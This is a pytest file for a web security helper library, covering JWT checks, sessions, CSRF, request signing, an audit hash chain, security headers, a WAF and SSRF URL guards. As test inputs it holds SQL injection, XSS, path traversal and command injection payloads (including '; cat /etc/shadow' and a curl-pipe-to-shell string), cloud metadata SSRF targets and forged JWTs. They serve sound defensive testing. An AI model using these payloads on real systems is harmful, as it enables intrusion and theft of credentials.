"""LOF v2 helpers (contract J): JWT, sessions, cookies, refresh rotation, CSRF, nonces, request signing, audit chain,
security headers, WAF and URL guards. All offline."""
import base64
import hashlib
import hmac
import json
import socket
import sys

import pytest

from linearjeph.lof import audit, csrf, headers, jwt, nonce, refresh, reqsign, session, url, waf

SECRET = "s3cret-" + "k" * 24
NOW = 1_800_000_000

try:
    import cryptography  # noqa: F401
    HAVE_CRYPTO = True
except ImportError:  # pragma: no cover
    HAVE_CRYPTO = False
needs_crypto = pytest.mark.skipif(not HAVE_CRYPTO, reason="cryptography not installed")


def b64(d):
    return base64.urlsafe_b64encode(d).rstrip(b"=").decode()


def forge(header, payload, key=SECRET, alg_hash=hashlib.sha256, sig=None):
    h = b64(json.dumps(header, separators=(",", ":")).encode())
    p = b64(json.dumps(payload, separators=(",", ":")).encode())
    s = hmac.new(key.encode(), (h + "." + p).encode(), alg_hash).digest() if sig is None else sig
    return h + "." + p + "." + b64(s)


# ------------------------------------------------------------------------------------------------ JWT
def test_jwt_hs256_roundtrip_and_claims():
    tok = jwt.sign({"sub": "u1"}, SECRET, kid="k1", ttl=60, issuer="api", audience="app", now=NOW)
    claims = jwt.verify(tok, {"k1": SECRET}, ["HS256"], issuer="api", audience="app", now=NOW + 5)
    assert claims["sub"] == "u1" and claims["exp"] == NOW + 60 and claims["iat"] == NOW
    assert jwt.decode_header(tok)["kid"] == "k1"


def test_jwt_known_hs256_vector():
    # RFC 7515 style: header {"alg":"HS256","typ":"JWT"} payload {"sub":"1234567890","exp":4102444800}
    tok = forge({"alg": "HS256", "typ": "JWT"}, {"sub": "1234567890", "exp": 4102444800})
    assert jwt.verify(tok, SECRET, ["HS256"], now=NOW)["sub"] == "1234567890"


def test_jwt_rejects_none_and_unknown_algorithms():
    tok = b64(b'{"alg":"none"}') + "." + b64(b'{"sub":"x","exp":9999999999}') + "."
    with pytest.raises(jwt.JwtError) as ei:
        jwt.verify(tok, SECRET, ["HS256"], now=NOW)
    assert ei.value.code == "alg_not_allowed"
    for bad in (["none"], ["None"], [], "HS256", ["HS999"]):
        with pytest.raises(ValueError):
            jwt.verify(tok, SECRET, bad, now=NOW)


def test_jwt_algorithm_must_be_in_the_allowlist():
    tok = jwt.sign({"a": 1}, SECRET, alg="HS512", now=NOW)
    with pytest.raises(jwt.JwtError) as ei:
        jwt.verify(tok, SECRET, ["HS256"], now=NOW)
    assert ei.value.code == "alg_not_allowed"
    assert jwt.verify(tok, SECRET, ["HS256", "HS512"], now=NOW)["a"] == 1


@pytest.mark.parametrize("field,value,code", [("iss", "other", "bad_issuer"), ("aud", "other", "bad_audience")])
def test_jwt_issuer_and_audience(field, value, code):
    tok = jwt.sign({"iss": "api", "aud": "app", field: value}, SECRET, now=NOW)
    with pytest.raises(jwt.JwtError) as ei:
        jwt.verify(tok, SECRET, ["HS256"], issuer="api", audience="app", now=NOW)
    assert ei.value.code == code


def test_jwt_audience_list_any_match():
    tok = jwt.sign({"aud": ["a", "b"]}, SECRET, now=NOW)
    assert jwt.verify(tok, SECRET, ["HS256"], audience=["x", "b"], now=NOW)


def test_jwt_expiry_leeway_nbf_and_max_age():
    tok = jwt.sign({"nbf": NOW + 30}, SECRET, ttl=100, now=NOW)
    with pytest.raises(jwt.JwtError) as ei:
        jwt.verify(tok, SECRET, ["HS256"], now=NOW)
    assert ei.value.code == "not_yet_valid"
    assert jwt.verify(tok, SECRET, ["HS256"], leeway=60, now=NOW)
    with pytest.raises(jwt.JwtError) as ei:
        jwt.verify(tok, SECRET, ["HS256"], now=NOW + 100)
    assert ei.value.code == "expired"
    assert jwt.verify(tok, SECRET, ["HS256"], leeway=10, now=NOW + 105)
    old = jwt.sign({}, SECRET, ttl=10000, now=NOW)
    with pytest.raises(jwt.JwtError) as ei:
        jwt.verify(old, SECRET, ["HS256"], max_age=60, now=NOW + 120)
    assert ei.value.code == "too_old"


def test_jwt_leeway_is_capped_at_60_seconds():
    tok = jwt.sign({}, SECRET, now=NOW)
    with pytest.raises(ValueError):
        jwt.verify(tok, SECRET, ["HS256"], leeway=61, now=NOW)
    with pytest.raises(ValueError):
        jwt.verify(tok, SECRET, ["HS256"], leeway=-1, now=NOW)


def test_jwt_exp_required_by_default():
    tok = jwt.sign({"x": 1}, SECRET, ttl=None, now=NOW)
    with pytest.raises(jwt.JwtError) as ei:
        jwt.verify(tok, SECRET, ["HS256"], now=NOW)
    assert ei.value.code == "missing_claim"
    assert jwt.verify(tok, SECRET, ["HS256"], require_exp=False, now=NOW)["x"] == 1


def test_jwt_tamper_and_wrong_key():
    tok = jwt.sign({"role": "user"}, SECRET, now=NOW)
    h, p, s = tok.split(".")
    evil = b64(json.dumps({"role": "admin", "exp": NOW + 999, "iat": NOW}).encode())
    for bad in (h + "." + evil + "." + s, tok[:-2] + ("AA" if not tok.endswith("AA") else "BB"), h + "." + p + "."):
        with pytest.raises(jwt.JwtError):
            jwt.verify(bad, SECRET, ["HS256"], now=NOW)
    with pytest.raises(jwt.JwtError) as ei:
        jwt.verify(tok, "another-secret-of-length-24", ["HS256"], now=NOW)
    assert ei.value.code == "bad_signature"


def test_jwt_rejects_crit_and_b64_false():
    for hdr in ({"alg": "HS256", "crit": ["exp"], "exp": 1}, {"alg": "HS256", "b64": False}):
        tok = forge(hdr, {"exp": NOW + 100})
        with pytest.raises(jwt.JwtError) as ei:
            jwt.verify(tok, SECRET, ["HS256"], now=NOW)
        assert ei.value.code == "crit"


def test_jwt_rejects_oversized_and_malformed_tokens():
    big = jwt.sign({"pad": "x" * 9000}, SECRET, now=NOW)
    with pytest.raises(jwt.JwtError) as ei:
        jwt.verify(big, SECRET, ["HS256"], now=NOW)
    assert ei.value.code == "too_large"
    assert jwt.verify(big, SECRET, ["HS256"], max_size=20000, now=NOW)
    for bad in ("", "a.b", "a.b.c.d", "....", "!!!.???.***", 123, None, b"\xff\xfe.x.y", "e30.e30."):
        with pytest.raises(jwt.JwtError):
            jwt.verify(bad, SECRET, ["HS256"], now=NOW)


def test_jwt_short_hmac_key_refused():
    with pytest.raises(jwt.JwtError):
        jwt.sign({}, "short", now=NOW)
    tok = forge({"alg": "HS256"}, {"exp": NOW + 10}, key="short")
    with pytest.raises(jwt.JwtError) as ei:
        jwt.verify(tok, "short", ["HS256"], now=NOW)
    assert ei.value.code == "bad_key"


def test_jwt_kid_rotation_and_unknown_kid():
    old, new = "old-secret-" + "o" * 20, "new-secret-" + "n" * 20
    keys = {"2025": old, "2026": new}
    assert jwt.verify(jwt.sign({}, old, kid="2025", now=NOW), keys, ["HS256"], now=NOW)
    assert jwt.verify(jwt.sign({}, new, kid="2026", now=NOW), keys, ["HS256"], now=NOW)
    with pytest.raises(jwt.JwtError) as ei:
        jwt.verify(jwt.sign({}, new, kid="2030", now=NOW), keys, ["HS256"], now=NOW)
    assert ei.value.code == "unknown_kid"
    with pytest.raises(jwt.JwtError) as ei:  # no kid with several keys is ambiguous
        jwt.verify(jwt.sign({}, new, now=NOW), keys, ["HS256"], now=NOW)
    assert ei.value.code == "unknown_kid"
    # a token signed with key A but claiming kid B must fail
    with pytest.raises(jwt.JwtError) as ei:
        jwt.verify(jwt.sign({}, old, kid="2026", now=NOW), keys, ["HS256"], now=NOW)
    assert ei.value.code == "bad_signature"


def test_jwt_jwks_with_oct_keys():
    jwks = {"keys": [{"kty": "oct", "kid": "a", "k": b64(SECRET.encode())},
                     {"kty": "oct", "kid": "b", "k": b64(b"b" * 32), "alg": "HS512"}]}
    assert jwt.verify(jwt.sign({}, SECRET, kid="a", now=NOW), jwks, ["HS256"], now=NOW)
    with pytest.raises(jwt.JwtError) as ei:  # key "b" is pinned to HS512
        jwt.verify(jwt.sign({}, "b" * 32, kid="b", now=NOW), jwks, ["HS256"], now=NOW)
    assert ei.value.code == "alg_key_mismatch"


# ---- asymmetric: needs `cryptography`
@pytest.fixture(scope="module")
def keys():
    if not HAVE_CRYPTO:
        pytest.skip("cryptography not installed")
    from cryptography.hazmat.primitives import serialization as s
    from cryptography.hazmat.primitives.asymmetric import ec, ed25519, rsa
    rsa_k = rsa.generate_private_key(65537, 2048)
    ec_k = ec.generate_private_key(ec.SECP256R1())
    ed_k = ed25519.Ed25519PrivateKey.generate()

    def pub(k):
        return k.public_key().public_bytes(s.Encoding.PEM, s.PublicFormat.SubjectPublicKeyInfo).decode()
    return {"rsa": rsa_k, "ec": ec_k, "ed": ed_k, "rsa_pub": pub(rsa_k), "ec_pub": pub(ec_k), "ed_pub": pub(ed_k)}


@needs_crypto
@pytest.mark.parametrize("alg,priv,pub", [("RS256", "rsa", "rsa_pub"), ("ES256", "ec", "ec_pub"), ("EdDSA", "ed", "ed_pub")])
def test_jwt_asymmetric_roundtrip(keys, alg, priv, pub):
    tok = jwt.sign({"sub": "u"}, keys[priv], alg=alg, kid="k", now=NOW)
    assert jwt.verify(tok, {"k": keys[pub]}, [alg], now=NOW)["sub"] == "u"
    assert jwt.verify(tok, keys[priv].public_key(), [alg], now=NOW)["sub"] == "u"
    bad = tok[:-4] + ("AAAA" if not tok.endswith("AAAA") else "BBBB")
    with pytest.raises(jwt.JwtError):
        jwt.verify(bad, keys[pub], [alg], now=NOW)


@needs_crypto
def test_jwt_es256_signature_is_raw_64_bytes(keys):
    tok = jwt.sign({}, keys["ec"], alg="ES256", now=NOW)
    sig = base64.urlsafe_b64decode(tok.split(".")[2] + "==")
    assert len(sig) == 64


@needs_crypto
def test_jwt_alg_confusion_hs256_with_public_key_is_refused(keys):
    # the classic attack: sign HS256 using the RSA public key text as the HMAC secret
    forged = forge({"alg": "HS256", "typ": "JWT"}, {"sub": "admin", "exp": NOW + 100}, key=keys["rsa_pub"])
    with pytest.raises(jwt.JwtError) as ei:
        jwt.verify(forged, keys["rsa_pub"], ["HS256", "RS256"], now=NOW)
    assert ei.value.code == "alg_key_mismatch"
    with pytest.raises(jwt.JwtError):
        jwt.verify(forged, {"k": keys["rsa_pub"]}, ["HS256", "RS256"], now=NOW)
    with pytest.raises(jwt.JwtError):
        jwt.sign({}, keys["rsa_pub"], alg="HS256")


@needs_crypto
def test_jwt_key_type_must_match_algorithm(keys):
    tok = jwt.sign({}, keys["ec"], alg="ES256", now=NOW)
    with pytest.raises(jwt.JwtError) as ei:
        jwt.verify(tok, keys["rsa_pub"], ["ES256"], now=NOW)
    assert ei.value.code == "alg_key_mismatch"
    with pytest.raises(jwt.JwtError):
        jwt.verify(tok, SECRET, ["ES256"], now=NOW)  # an HMAC secret is not an EC key
    with pytest.raises(jwt.JwtError):
        jwt.sign({}, keys["rsa_pub"], alg="RS256")  # a public key cannot sign


@needs_crypto
def test_jwt_jwks_rsa_and_ec_jwk(keys):
    nums = keys["rsa"].public_key().public_numbers()
    jwk = {"kty": "RSA", "kid": "r1", "alg": "RS256", "use": "sig",
           "n": b64(nums.n.to_bytes((nums.n.bit_length() + 7) // 8, "big")),
           "e": b64(nums.e.to_bytes((nums.e.bit_length() + 7) // 8, "big"))}
    tok = jwt.sign({}, keys["rsa"], alg="RS256", kid="r1", now=NOW)
    assert jwt.verify(tok, {"keys": [jwk]}, ["RS256"], now=NOW)
    # a JWK pinned to RS256 refuses an ES256 token even when the allowlist permits both
    ec_tok = jwt.sign({}, keys["ec"], alg="ES256", kid="r1", now=NOW)
    with pytest.raises(jwt.JwtError):
        jwt.verify(ec_tok, {"keys": [jwk]}, ["RS256", "ES256"], now=NOW)


def test_jwt_asymmetric_without_cryptography_raises_import_error(monkeypatch):
    for name in [m for m in sys.modules if m == "cryptography" or m.startswith("cryptography.")]:
        monkeypatch.setitem(sys.modules, name, None)
    monkeypatch.setitem(sys.modules, "cryptography", None)
    tok = b64(b'{"alg":"RS256"}') + "." + b64(b'{"exp":9999999999}') + "." + b64(b"sig")
    pem = "-----BEGIN PUBLIC KEY-----\nAAAA\n-----END PUBLIC KEY-----"
    with pytest.raises(ImportError, match="pip install cryptography"):
        jwt.verify(tok, pem, ["RS256"], now=NOW)
    with pytest.raises(ImportError, match="pip install cryptography"):
        jwt.sign({}, pem, alg="ES256")
    # HS256 never needs it
    assert jwt.verify(jwt.sign({}, SECRET, now=NOW), SECRET, ["HS256"], now=NOW) == {"exp": NOW + 3600, "iat": NOW}


# ------------------------------------------------------------------------------------------------ session and cookies
def test_session_sign_verify_roundtrip_and_format():
    tok = session.sign({"uid": 42, "role": "admin"}, SECRET, ttl=600, now=NOW)
    assert tok.startswith("lofs1.") and tok.count(".") == 2
    assert session.verify(tok, SECRET, now=NOW + 599) == {"uid": 42, "role": "admin"}


def test_session_documented_format_matches_hmac():
    tok = session.sign("v", SECRET, ttl=60, now=NOW)
    _, payload, mac = tok.split(".")
    want = hmac.new(SECRET.encode(), ("lofs1." + payload).encode(), hashlib.sha256).digest()
    assert mac == b64(want)
    assert base64.urlsafe_b64decode(payload + "==") == b'{"exp":%d,"iat":%d,"v":"v"}' % (NOW + 60, NOW)


def test_session_expiry_tamper_and_rotation():
    tok = session.sign("x", SECRET, ttl=10, now=NOW)
    with pytest.raises(session.SessionError) as ei:
        session.verify(tok, SECRET, now=NOW + 10)
    assert ei.value.code == "expired"
    parts = tok.split(".")
    for bad in (parts[0] + "." + b64(b'{"exp":9999999999,"v":"admin"}') + "." + parts[2], tok + "x", "lofs1.a.b", "", None):
        with pytest.raises(session.SessionError):
            session.verify(bad, SECRET, now=NOW)
    old, new = "old-" + "o" * 20, "new-" + "n" * 20
    signed_old = session.sign("u", old, now=NOW)
    assert session.verify(signed_old, [new, old], now=NOW) == "u"
    with pytest.raises(session.SessionError):
        session.verify(signed_old, [new], now=NOW)
    assert session.verify(session.sign("u", [new, old], now=NOW), new, now=NOW) == "u"


def test_session_refuses_weak_secret_and_bad_ttl():
    with pytest.raises(ValueError):
        session.sign("x", "short")
    for ttl in (0, -5, 1.5, True):
        with pytest.raises(ValueError):
            session.sign("x", SECRET, ttl=ttl)


def test_cookie_header_attributes_and_host_prefix():
    h = session.cookie_header("__Host-sid", "abc", max_age=3600)
    assert h == "__Host-sid=abc; Path=/; Max-Age=3600; Secure; HttpOnly; SameSite=Lax"
    assert "SameSite=Strict" in session.cookie_header("sid", "v", same_site="strict")
    assert session.cookie_options("sid", host_prefix=True)["name"] == "__Host-sid"
    with pytest.raises(ValueError):
        session.cookie_options("__Host-sid", domain="example.com")
    with pytest.raises(ValueError):
        session.cookie_options("__Host-sid", path="/app")
    with pytest.raises(ValueError):
        session.cookie_options("__Host-sid", secure=False)
    with pytest.raises(ValueError):
        session.cookie_options("sid", same_site="None")


@pytest.mark.parametrize("value", ["a;b", "a\r\nSet-Cookie: x=1", "a b", "a,b", 'a"b'])
def test_cookie_value_injection_refused(value):
    with pytest.raises(ValueError):
        session.cookie_header("sid", value)


# ------------------------------------------------------------------------------------------------ refresh rotation
def test_refresh_rotation_chain_and_family_stays():
    store = refresh.MemoryStore()
    first = refresh.issue(None, store, now=NOW)
    second = refresh.rotate(first["token"], store, now=NOW + 1)
    third = refresh.rotate(second["token"], store, now=NOW + 2)
    assert first["family"] == second["family"] == third["family"]
    assert len({first["token"], second["token"], third["token"]}) == 3
    assert first["token"].startswith("lofr1.") and not store.is_revoked(first["family"])


def test_refresh_reuse_revokes_the_whole_family():
    store = refresh.MemoryStore()
    a = refresh.issue(None, store, now=NOW)
    b = refresh.rotate(a["token"], store, now=NOW + 1)
    with pytest.raises(refresh.RefreshReuse) as ei:  # the stolen, already spent token comes back
        refresh.rotate(a["token"], store, now=NOW + 2)
    assert ei.value.family == a["family"] and ei.value.code == "reused"
    with pytest.raises(refresh.RefreshError) as ei:  # the legitimate newest token is dead too
        refresh.rotate(b["token"], store, now=NOW + 3)
    assert ei.value.code == "revoked"
    with pytest.raises(refresh.RefreshError):
        refresh.issue(a["family"], store)


def test_refresh_other_families_unaffected_and_errors():
    store = refresh.MemoryStore()
    a, other = refresh.issue(None, store, now=NOW), refresh.issue(None, store, now=NOW)
    refresh.rotate(a["token"], store, now=NOW)
    with pytest.raises(refresh.RefreshReuse):
        refresh.rotate(a["token"], store, now=NOW)
    assert refresh.rotate(other["token"], store, now=NOW)
    short = refresh.issue(None, store, ttl=10, now=NOW)
    with pytest.raises(refresh.RefreshError) as ei:
        refresh.rotate(short["token"], store, now=NOW + 10)
    assert ei.value.code == "expired"
    for bad in ("", "nope", "lofr1.a", "lofr1.a.b.c", None, "lofr1." + "x" * 400):
        with pytest.raises(refresh.RefreshError):
            refresh.rotate(bad, store)
    with pytest.raises(refresh.RefreshError) as ei:
        refresh.rotate("lofr1.fam.unknownsecret", store)
    assert ei.value.code == "unknown"


def test_refresh_store_keeps_only_hashes_and_revoke():
    store = refresh.MemoryStore()
    t = refresh.issue("fam1", store, now=NOW)
    assert t["token"] not in store._tokens and hashlib.sha256(t["token"].encode()).hexdigest() in store._tokens
    refresh.revoke("fam1", store)
    with pytest.raises(refresh.RefreshError) as ei:
        refresh.rotate(t["token"], store, now=NOW)
    assert ei.value.code == "revoked"


# ------------------------------------------------------------------------------------------------ CSRF
def test_csrf_issue_verify_and_session_binding():
    tok = csrf.issue("sess-1", SECRET, now=NOW)
    assert csrf.verify(tok, "sess-1", SECRET, submitted=tok, now=NOW + 5)
    with pytest.raises(csrf.CsrfError) as ei:
        csrf.verify(tok, "sess-2", SECRET, now=NOW)
    assert ei.value.code == "bad_signature"
    with pytest.raises(csrf.CsrfError) as ei:
        csrf.verify(tok, "sess-1", SECRET, submitted=csrf.issue("sess-1", SECRET, now=NOW), now=NOW)
    assert ei.value.code == "mismatch"
    assert csrf.verify(tok, "sess-1", SECRET, now=NOW + 13 * 3600)  # no timestamp: lives as long as the session
    assert csrf.is_valid(tok, "sess-1", "different-secret-of-24-chars", now=NOW) is False


@pytest.mark.parametrize("bad", ["", "lofcsrf1", "a", "a.b.c", ".mac", "AAAA.!!!"])
def test_csrf_malformed_tokens(bad):
    assert csrf.is_valid(bad, "s", SECRET, now=NOW) is False


def test_csrf_tokens_are_unique_and_secret_checked():
    assert csrf.issue("s", SECRET) != csrf.issue("s", SECRET)
    with pytest.raises(ValueError):
        csrf.issue("s", "short")
    with pytest.raises(ValueError):
        csrf.issue("", SECRET)


# ------------------------------------------------------------------------------------------------ nonce
def test_nonce_replay_protection_and_expiry():
    t = [1000.0]
    store = nonce.MemoryStore(clock=lambda: t[0])
    assert nonce.check(store, "nonce-12345678", ttl=60) is True
    assert nonce.check(store, "nonce-12345678", ttl=60) is False
    t[0] += 61
    assert nonce.check(store, "nonce-12345678", ttl=60) is True


def test_nonce_rejects_bad_values_and_fails_closed_when_full():
    store = nonce.MemoryStore(max_entries=2)
    for bad in ("", "short", "x" * 300, None, 12345678):
        assert nonce.check(store, bad) is False
    assert nonce.check(store, "aaaaaaaa1") and nonce.check(store, "aaaaaaaa2")
    assert nonce.check(store, "aaaaaaaa3") is False  # full of live nonces: refuse rather than forget one
    with pytest.raises(ValueError):
        nonce.check(store, "aaaaaaaa4", ttl=0)


# ------------------------------------------------------------------------------------------------ request signing
def test_request_signing_roundtrip_and_canonical_string():
    body = b'{"amount_kobo":5000}'
    h = reqsign.sign_request("post", "/internal/payout?x=1", body, SECRET, timestamp=NOW, nonce="n-0000001")
    assert h["LOF-Content-SHA256"] == hashlib.sha256(body).hexdigest()
    to_sign = "\n".join(["lofreq1", "POST", "/internal/payout?x=1", str(NOW), h["LOF-Content-SHA256"], "n-0000001"])  # nonce is an optional sixth line
    want = hmac.new(SECRET.encode(), to_sign.encode(), hashlib.sha256).hexdigest()
    assert h["LOF-Request-Signature"] == "t=%d,v1=%s" % (NOW, want)
    assert reqsign.verify_request("POST", "/internal/payout?x=1", body, h, SECRET, now=NOW + 10)


@pytest.mark.parametrize("mutate", ["method", "path", "body", "time", "secret", "sig"])
def test_request_signing_detects_changes(mutate):
    body = b"payload"
    h = reqsign.sign_request("POST", "/a", body, SECRET, timestamp=NOW)
    args = dict(method="POST", path="/a", body=body, headers=h, secret=SECRET, now=NOW)
    if mutate == "method":
        args["method"] = "PUT"
    elif mutate == "path":
        args["path"] = "/b"
    elif mutate == "body":
        args["body"] = b"payload2"
    elif mutate == "time":
        args["now"] = NOW + 301
    elif mutate == "secret":
        args["secret"] = "different-secret-of-24-chars"
    else:
        args["headers"] = {"LOF-Request-Signature": h["LOF-Request-Signature"][:-1] + "0"}
    assert reqsign.verify_request(**args) is False


def test_request_signing_nonce_single_use_and_case_insensitive_headers():
    store = nonce.MemoryStore()
    h = reqsign.sign_request("GET", "/x", None, SECRET, timestamp=NOW, nonce="unique-nonce-1")
    lower = {k.lower(): v for k, v in h.items()}
    assert reqsign.verify_request("GET", "/x", None, lower, SECRET, now=NOW, nonce_store=store) is True
    assert reqsign.verify_request("GET", "/x", None, lower, SECRET, now=NOW, nonce_store=store) is False
    nonceless = reqsign.sign_request("GET", "/x", None, SECRET, timestamp=NOW)
    assert reqsign.verify_request("GET", "/x", None, nonceless, SECRET, now=NOW, nonce_store=store) is False
    # a forged request must not burn the real nonce
    store2 = nonce.MemoryStore()
    bad = dict(h, **{"LOF-Request-Signature": "t=%d,v1=%s" % (NOW, "0" * 64)})
    assert reqsign.verify_request("GET", "/x", None, bad, SECRET, now=NOW, nonce_store=store2) is False
    assert reqsign.verify_request("GET", "/x", None, h, SECRET, now=NOW, nonce_store=store2) is True


# ------------------------------------------------------------------------------------------------ audit chain
def _chain(n=3):
    prev, out = audit.GENESIS, []
    for i in range(1, n + 1):
        ev = audit.chain_event(prev, i, "2026-12-20T10:00:0%dZ" % i, "staff:%d" % i, "limit.change", "acct_1",
                               {"from": 100 * i, "to": 200 * i, "note": "café"})
        out.append(ev)
        prev = ev["hash"]
    return out


def test_audit_three_event_chain_matches_contract_d():
    evs = _chain(3)
    # recompute by hand per contract D: sha256(prev + "\n" + canonical({seq, at, actor, action, target, data}))
    prev = "0" * 64
    for ev in evs:
        body = {k: ev[k] for k in ("seq", "at", "actor", "action", "target", "data")}
        text = json.dumps(body, sort_keys=True, separators=(",", ":"), ensure_ascii=False)
        prev = hashlib.sha256((prev + "\n" + text).encode("utf-8")).hexdigest()
        assert ev["hash"] == prev
    res = audit.verify_chain(evs)
    assert res == {"ok": True, "head_seq": 3, "head_hash": evs[-1]["hash"], "first_bad_seq": None, "count": 3}


def test_audit_detects_tampering_gaps_and_reordering():
    evs = _chain(4)
    tampered = [dict(e) for e in evs]
    tampered[1]["data"] = {"from": 1, "to": 999999}
    assert audit.verify_chain(tampered)["first_bad_seq"] == 2
    assert audit.verify_chain(evs[:1] + evs[2:])["first_bad_seq"] == 3  # a deleted event
    assert audit.verify_chain([evs[1], evs[0], evs[2]])["ok"] is False
    relinked = [dict(e) for e in evs]
    relinked[2]["prev_hash"] = "f" * 64
    assert audit.verify_chain(relinked)["first_bad_seq"] == 3
    assert audit.verify_chain(evs[1:])["ok"] is False  # an excerpt without an anchor cannot prove its start


def test_audit_excerpt_with_anchor_empty_and_dict_input():
    evs = _chain(5)
    assert audit.verify_chain(evs[2:], prev_hash=evs[1]["hash"])["ok"] is True
    assert audit.verify_chain(evs[2:], prev_hash="0" * 64)["ok"] is False
    assert audit.verify_chain([])["ok"] is True
    assert audit.verify_chain({"events": evs})["head_seq"] == 5
    assert audit.verify_chain([{"seq": 1}, "junk"])["ok"] is False


def test_audit_refuses_floats_in_event_data():
    with pytest.raises(ValueError):
        audit.chain_event(audit.GENESIS, 1, "t", "a", "b", "c", {"amount": 1.5})
    ev = audit.chain_event(audit.GENESIS, 1, "t", "a", "b", "c", {"amount": 1})
    ev["data"] = {"amount": 1.5}
    assert audit.verify_chain([ev])["ok"] is False


# ------------------------------------------------------------------------------------------------ headers
def test_security_headers_defaults_and_nonce():
    h = headers.secure()
    assert h.nonce and ("'nonce-%s'" % h.nonce) in h["Content-Security-Policy"]
    assert "frame-ancestors 'none'" in h["Content-Security-Policy"] and "object-src 'none'" in h["Content-Security-Policy"]
    assert h["Strict-Transport-Security"] == "max-age=31536000; includeSubDomains"
    assert h["X-Content-Type-Options"] == "nosniff" and h["X-Frame-Options"] == "DENY"
    assert h["Referrer-Policy"] and h["Permissions-Policy"] and h["Cross-Origin-Opener-Policy"] == "same-origin"
    assert headers.secure().nonce != h.nonce
    assert "unsafe-inline" not in h["Content-Security-Policy"]


def test_security_headers_api_mode_options_and_injection():
    h = headers.secure({"api": True, "preload": True})
    assert h["Content-Security-Policy"].startswith("default-src 'none'") and h["Cache-Control"] == "no-store"
    assert h["Strict-Transport-Security"].endswith("preload")
    assert "Strict-Transport-Security" not in headers.secure({"hsts_max_age": 0})
    assert "img-src 'self' https://cdn.example.com" in headers.secure({"csp": {"img-src": "'self' https://cdn.example.com"}})["Content-Security-Policy"]
    for bad in ({"csp": {"script-src": "'self'\r\nX: y"}}, {"csp": {"a;b": "c"}}, {"csp": {"x": "a; script-src *"}},
                {"preload": True, "hsts_max_age": 100}, {"frame": "ALLOW"}, {"referrer": "x\ny"}):
        with pytest.raises(ValueError):
            headers.secure(bad)
    with pytest.raises(ValueError):
        headers.secure(nonce="short")


# ------------------------------------------------------------------------------------------------ WAF
@pytest.mark.parametrize("kw,cat", [
    ({"query": "id=1' OR 1=1--"}, "sqli"),
    ({"query": "q=1 UNION SELECT username,password FROM users"}, "sqli"),
    ({"query": "id=1;DROP TABLE users"}, "sqli"),
    ({"query": "x=1 AND SLEEP(5)"}, "sqli"),
    ({"query": "q=%3Cscript%3Ealert(1)%3C%2Fscript%3E"}, "xss"),
    ({"body": {"bio": "<img src=x onerror=alert(1)>"}}, "xss"),
    ({"body": {"link": "javascript:alert(1)"}}, "xss"),
    ({"path": "/files/../../etc/passwd"}, "traversal"),
    ({"query": "f=..%252f..%252fetc%252fpasswd"}, "traversal"),
    ({"query": "host=8.8.8.8; cat /etc/shadow"}, "cmdi"),
    ({"body": {"name": "$(whoami)"}}, "cmdi"),
    ({"body": b'{"deep": {"list": ["ok", "a && curl http://x/y | sh"]}}'}, "cmdi"),
])
def test_waf_detects_attack_shapes(kw, cat):
    r = waf.inspect(mode="block", **kw)
    assert r["blocked"] is True and r["action"] == "block"
    assert cat in {f["category"] for f in r["findings"]}


@pytest.mark.parametrize("kw", [
    {"query": "q=blue+shoes&page=2"},
    {"body": {"note": "Please select the union card and drop me a line; my id is 42"}},
    {"body": {"name": "O'Brien", "bio": "I like cats and dogs = great"}},
    {"path": "/api/accounts/123/transactions", "query": "from=2026-01-01&to=2026-02-01"},
    {"body": {"email": "a.b+c@example.com", "memo": "rent -- december"}},
    {"body": "plain text with a / slash and a <3 heart"},
])
def test_waf_benign_inputs_are_not_blocked(kw):
    assert waf.inspect(mode="block", **kw)["blocked"] is False


def test_waf_modes_report_only_default_and_off():
    attack = {"query": "q=<script>alert(1)</script>"}
    r = waf.inspect(**attack)
    assert r["action"] == "report" and r["blocked"] is False and r["score"] >= 50
    assert waf.inspect(mode="off", **attack) == {"score": 0, "findings": [], "action": "allow", "blocked": False}
    assert waf.inspect(mode="block", block_score=101, **attack)["blocked"] is False
    with pytest.raises(ValueError):
        waf.inspect(mode="deny")


def test_waf_is_bounded_on_huge_and_deep_input():
    deep = cur = {}
    for _ in range(50):
        cur["k"] = {}
        cur = cur["k"]
    cur["v"] = "<script>"
    assert waf.inspect(body=deep, mode="block")["blocked"] is False  # beyond the depth limit: skipped, no crash
    big = {"items": ["x"] * 5000 + ["<script>alert(1)</script>"]}
    assert waf.inspect(body=big, mode="block")["blocked"] is False  # beyond the string cap
    assert waf.inspect(body=b"\xff\xfe not json", mode="block")["score"] == 0


# ------------------------------------------------------------------------------------------------ URL guards
PUBLIC = lambda host: ["93.184.216.34"]  # noqa: E731


@pytest.mark.parametrize("target", [
    "http://example.com/x",                    # scheme not allowed (https only by default)
    "ftp://example.com/x", "file:///etc/passwd", "gopher://example.com", "javascript:alert(1)",
    "https://user:pw@example.com/",
    "https://localhost/", "https://app.localhost/", "https://metadata.google.internal/", "https://db.internal/",
    "https://127.0.0.1/", "https://[::1]/", "https://10.0.0.5/", "https://192.168.1.1/", "https://172.16.0.1/",
    "https://169.254.169.254/latest/meta-data/", "https://[fd00:ec2::254]/", "https://100.64.0.1/", "https://0.0.0.0/",
    "https://[::ffff:127.0.0.1]/", "https://[::ffff:169.254.169.254]/", "https://[64:ff9b::7f00:1]/", "https://[2002:7f00:1::]/",
    "https://224.0.0.1/", "https://2130706433/", "https://0x7f.1/", "https://017700000001/", "https://127.1/",
    "https://", "", "not a url", "https://exa mple.com/",
])
def test_safe_outbound_refuses(target):
    with pytest.raises(url.UnsafeUrl):
        url.safe_outbound(target, resolver=PUBLIC)


def test_safe_outbound_resolves_dns_and_refuses_any_private_answer():
    ok = url.safe_outbound("https://api.example.com:8443/v1", resolver=lambda h: ["93.184.216.34", "2606:2800:220:1::1"])
    assert ok["host"] == "api.example.com" and ok["port"] == 8443 and "93.184.216.34" in ok["ips"]
    with pytest.raises(url.UnsafeUrl) as ei:  # DNS rebinding style: one public and one private answer
        url.safe_outbound("https://evil.example.com/", resolver=lambda h: ["93.184.216.34", "127.0.0.1"])
    assert ei.value.code == "private_address"
    with pytest.raises(url.UnsafeUrl):
        url.safe_outbound("https://evil.example.com/", resolver=lambda h: ["169.254.169.254"])
    with pytest.raises(url.UnsafeUrl):
        url.safe_outbound("https://nx.example.com/", resolver=lambda h: [])

    def boom(h):
        raise socket.gaierror("nope")
    with pytest.raises(url.UnsafeUrl) as ei:
        url.safe_outbound("https://nx.example.com/", resolver=boom)
    assert ei.value.code == "unresolvable_host"


def test_safe_outbound_options_ports_hosts_schemes():
    assert url.safe_outbound("http://example.com/", allow_schemes=("http", "https"), resolver=PUBLIC)["port"] == 80
    with pytest.raises(url.UnsafeUrl):
        url.safe_outbound("https://example.com:22/", allow_ports=(443,), resolver=PUBLIC)
